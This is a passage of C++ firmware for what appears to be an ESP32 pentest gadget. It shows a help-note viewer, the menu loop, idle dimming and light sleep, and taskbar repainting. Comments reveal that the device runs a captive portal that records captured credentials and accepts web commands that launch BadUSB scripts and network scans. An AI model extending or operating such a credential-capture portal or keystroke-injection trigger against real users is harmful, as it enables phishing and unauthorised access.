          int tagLen = 0; while (tagLen < n && buf[tagLen] != ':' && buf[tagLen] != ' ') tagLen++;
          char tag[12]; int tl = tagLen < 11 ? tagLen : 11; memcpy(tag, buf, tl); tag[tl] = 0;
          float cs = (ts > 1.5f) ? ts * 0.9f : ts;
          d.setText(color::Black, color::Orange, cs);
          int padX = (int)(3 * ts), tw = d.textWidth(tag), chipH = lineH - 1;
          d.fillRoundRect(margin, yy - 1, tw + 2 * padX, chipH, chipH / 3, color::Orange);
          d.text(margin + padX, yy + (chipH - d.fontHeight()) / 2, tag);
          if (tagLen < n) {                                              // ": the rest of the summary"
            d.setText(theme().menuTextUnfoc, theme().menuBg, ts);
            d.text(margin + tw + 2 * padX + (int)(3 * ts), yy, buf + tagLen);
          }
        } else {
          d.setText(theme().menuTextUnfoc, theme().menuBg, ts);
          d.text(margin, yy, buf);
        }
      }
      // --- scrollbar (known-good colours) ---
      if (nlines > rows) {
        int trkY = bodyY, trkH = rows * lineH;
        d.fillRect(W - 4, trkY, 3, trkH, color::DarkGray);               // track
        int thH = trkH * rows / nlines; if (thH < 8) thH = 8;
        int thY = trkY + (trkH - thH) * top / (nlines - rows);
        d.fillRect(W - 4, thY, 3, thH, color::White);                    // thumb
      }
      // --- footer hint ---
      d.fillRect(0, H - footH, W, footH, theme().menuBg);
      d.setText(color::Gray, theme().menuBg, (H >= 200) ? 1.4f : 1.0f);
      d.text(margin, H - footH + 1, (top + rows < nlines) ? "UP/DN scroll   I/BACK close" : "I/BACK close");
      d.flush();
      redraw = false;
    }
    in.update();                                           // MUST poll the hardware each frame or keys never register (freeze)
    Nav n = in.next();
    char c = in.nextChar();
    if (!c && s_injKey) { c = s_injKey; s_injKey = 0; }   // serial 'key' injection (e.g. 'i' to close)
    if (n == Nav::NONE) { int rq; n = pollSerial(rq); }    // also pump the serial console: `shot`, serial nav
    if (n == Nav::BACK || c == 'i' || c == 'I') break;
    if ((n == Nav::DOWN || n == Nav::RIGHT) && top + rows < nlines) { top++; redraw = true; }
    else if ((n == Nav::UP || n == Nav::LEFT) && top > 0) { top--; redraw = true; }
    else if (n == Nav::SELECT) { if (top + rows < nlines) { top += rows; if (top > nlines - rows) top = nlines - rows; redraw = true; } else break; }
    delay(15);
  }
}

void Kernel::loop() {
  boardLedPoll();   // clear any timed LED blink when due (non-blocking cue cleanup)
  Input* in = board().input;
  in->update();
  char ch = in->nextChar();
  Nav n0 = in->next();   // first nav of this frame (also used for idle/activity)
  // Remote input from the captive portal /nav-input (drives the menu from a browser).
  if (!ch && s_injKey) { ch = s_injKey; s_injKey = 0; }
  if (n0 == Nav::NONE && s_webNav != Nav::NONE) { n0 = s_webNav; s_webNav = Nav::NONE; }

  // Power management (V1): dim the screen after dim_after seconds of menu idle,
  // then blank it after a further sleep_after; any input wakes it. Values in the
  // SD config (seconds); 0 disables that stage.
  static uint32_t lastAct = millis();
  static bool     dimmed  = false;
  // Re-read brightness every tick (A3): changing Brightness in Settings must take
  // effect on the next wake, not stay pinned to the boot value.
  int normalPct = storage().cfgInt("brightness", 89) * 100 / 255;   // 0-255 (V1 default 89 = 35%)
  if (normalPct <= 0) normalPct = 35;
  if (ch || n0 != Nav::NONE) {
    lastAct = millis();
    if (dimmed) { boardSetBrightness(normalPct); dimmed = false; }
  }
  uint32_t idle = millis() - lastAct;
  int dimAfter   = storage().cfgInt("dim_after", 0);
  int dimLevel   = storage().cfgInt("dim_level", 10);
  int sleepAfter = storage().cfgInt("sleep_after", 0);
  if (dimAfter > 0 && !dimmed && idle >= (uint32_t)dimAfter * 1000UL) {
    boardSetBrightness(dimLevel > normalPct ? normalPct : dimLevel);   // never brighten
    dimmed = true;
  }
  if (sleepAfter > 0 && idle >= (uint32_t)(dimAfter + sleepAfter) * 1000UL) {
    // V1 real light sleep: 150 ms timer-wake slices scanning the matrix keyboard;
    // RAM/state kept, instant resume on ANY key. Only runs at the menu, never
    // mid-operation. Fixes A2: the old path just set brightness 0 without latching
    // `dimmed`, so wake never restored and the screen stuck black.
    Serial.println(F("[POWER] light sleep (wake: any key)"));
    boardDisplaySleep();
    boardSetBrightness(0);
    bool wifiWas = (WiFi.getMode() != WIFI_MODE_NULL);
    if (wifiWas) esp_wifi_stop();
    for (;;) {
      esp_sleep_enable_timer_wakeup(150000ULL);   // 150 ms slice
      esp_light_sleep_start();
      in->update();                                // scan the keyboard
      if (in->nextChar() || in->next() != Nav::NONE) break;   // any key -> wake
    }
    if (wifiWas) { WiFi.mode(WIFI_STA); WiFi.begin(); }   // re-arm WiFi, non-blocking
    boardDisplayWake();
    boardSetBrightness(normalPct);
    dimmed = false;
    lastAct = millis();
    if (s_menu) s_menu->draw();   // clean redraw after wake (V1 lastIndex=-1)
    return;                        // consume this frame; the wake key only wakes
  }

  // Ctrl+Backspace at the menu (V1). Consume the BACK so the menu ignores it.
  if (board().input->modCtrl() && n0 == Nav::BACK) {
    n0 = Nav::NONE;
    doTheThing(*board().display, *board().input);
    if (s_menu) s_menu->draw();
    lastAct = millis();
    return;
  }

  // 'I' at the menu (not while typing a search) opens the current module's help note.
  if ((ch == 'I' || ch == 'i') && s_menu && !s_menu->searching()) {
    int idx = s_menu->index();
    const char* nm = (idx >= 0 && idx < s_count && s_labels[idx]) ? s_labels[idx] : "Module";
    const char* t = moduleHelp(nm);
    showModuleHelp(*board().display, nm,
                   t ? t : "No note yet for this module.\n\nPress I on another entry, or check back later.");
    if (s_menu) s_menu->draw();
    lastAct = millis();
    return;
  }
  if (ch && s_menu) s_menu->handleChar(ch);   // type-to-search
  if (n0 != Nav::NONE) {
    int r = s_menu ? s_menu->handle(n0) : -2;
    if (r >= 0 && r < s_count) { runModule(r); lastAct = millis(); }
  }
  Nav n;
  while ((n = in->next()) != Nav::NONE) {
    int r = s_menu ? s_menu->handle(n) : -2;
    if (r >= 0 && r < s_count) { runModule(r); lastAct = millis(); }
  }
  int rq; Nav sn = pollSerial(rq);
  if (rq >= 0 && rq < s_count) { runModule(rq); lastAct = millis(); }
  else if (sn != Nav::NONE) {
    int r = s_menu ? s_menu->handle(sn) : -2;
    if (r >= 0 && r < s_count) { runModule(r); lastAct = millis(); }
  }
  // Marquee tick: scroll the selected menu label if it overflows (categorized menu only).
#if !defined(BOARD_PAPERMONO)   // e-paper: a scrolling label would refresh the panel non-stop
  if (s_menu && s_activeModule == nullptr && !s_menu->searching()) {
    static uint32_t lastMarq = 0;
    if (millis() - lastMarq > 110) { lastMarq = millis(); s_menu->tick(); }
  }
#endif
  // Live taskbar: the top bar (Sta softAP clients, Pwd captured creds, P: portal, C: uplink, battery)
  // all change on their own while the user sits at the menu. Repaint JUST the taskbar strip directly
  // to the panel every 500ms -- not the whole menu. At the menu the display's transient canvas is
  // released after each flush, so g_ points at the panel and drawing the opaque strip over itself is
  // flicker-free and cheap (the A4 note below is about the OLD full-menu s_menu->draw() refresh, which
  // DID flicker when the 8bpp canvas could not allocate). Guard on !isBuffered() so we never paint into
  // a stale canvas; skip while searching (the search box owns the top strip).
  if (s_menu && s_activeModule == nullptr && !s_menu->searching()) {
    static uint32_t lastTbChk = 0;
    Display& tbd = *board().display;
    if (millis() - lastTbChk > 500 && !tbd.isBuffered()) {
      lastTbChk = millis();
      // paints the top strip ONLY when Sta/Pwd/P/C/battery changed (no periodic flicker). The flush matters
      // only on a permanent canvas (PaperMono, P4 after a video): drawing direct, it does nothing.
      if (drawTaskbarIfChanged(tbd)) tbd.flushLazy();
    }
  }
#if defined(BOARD_TAB5)
  // IMU auto-rotate (Settings toggle), at the menu only: a module keeps its orientation.
  if (s_menu && s_activeModule == nullptr && storage().cfgInt("auto_rotate", 0)) {
    extern bool boardAutoRotatePoll();
    if (boardAutoRotatePoll()) s_menu->draw();
  }
#endif
  kernelPumpBackground();   // V1: service the global captive portal from the menu loop
  // V1 web commands (e.g. /run-badusb-script, /scan-network) launch a device action
  // from the captive portal while the device sits at the menu. The portal pump above
  // runs kernelRequestModule() which records s_chainReq; honour it HERE too (not only
  // at a module's return), so a web-triggered module runs from the menu with no
  // re-entrancy. Matches V1, where the web handler ran the action inline.
  if (s_chainReq >= 0) {
    int nx = s_chainReq; s_chainReq = -1;
    String arg = s_chainArg; s_chainArg = "";
    runModule(nx, arg.c_str());
    lastAct = millis();
  }
  // (A4 periodic taskbar refresh REMOVED: a full s_menu->draw() every 1s flickered the
  // whole menu whenever the 8bpp canvas couldn't allocate on this marginal heap -> direct
  // full-screen clear every second. The menu now redraws only on a nav/char event, like
  // before, which is flicker-free. V1's 1s taskbar tick used a separate 12px sprite we
  // don't have; the taskbar simply refreshes on the next keypress instead.)
  delay(5);
}

}  // namespace evil
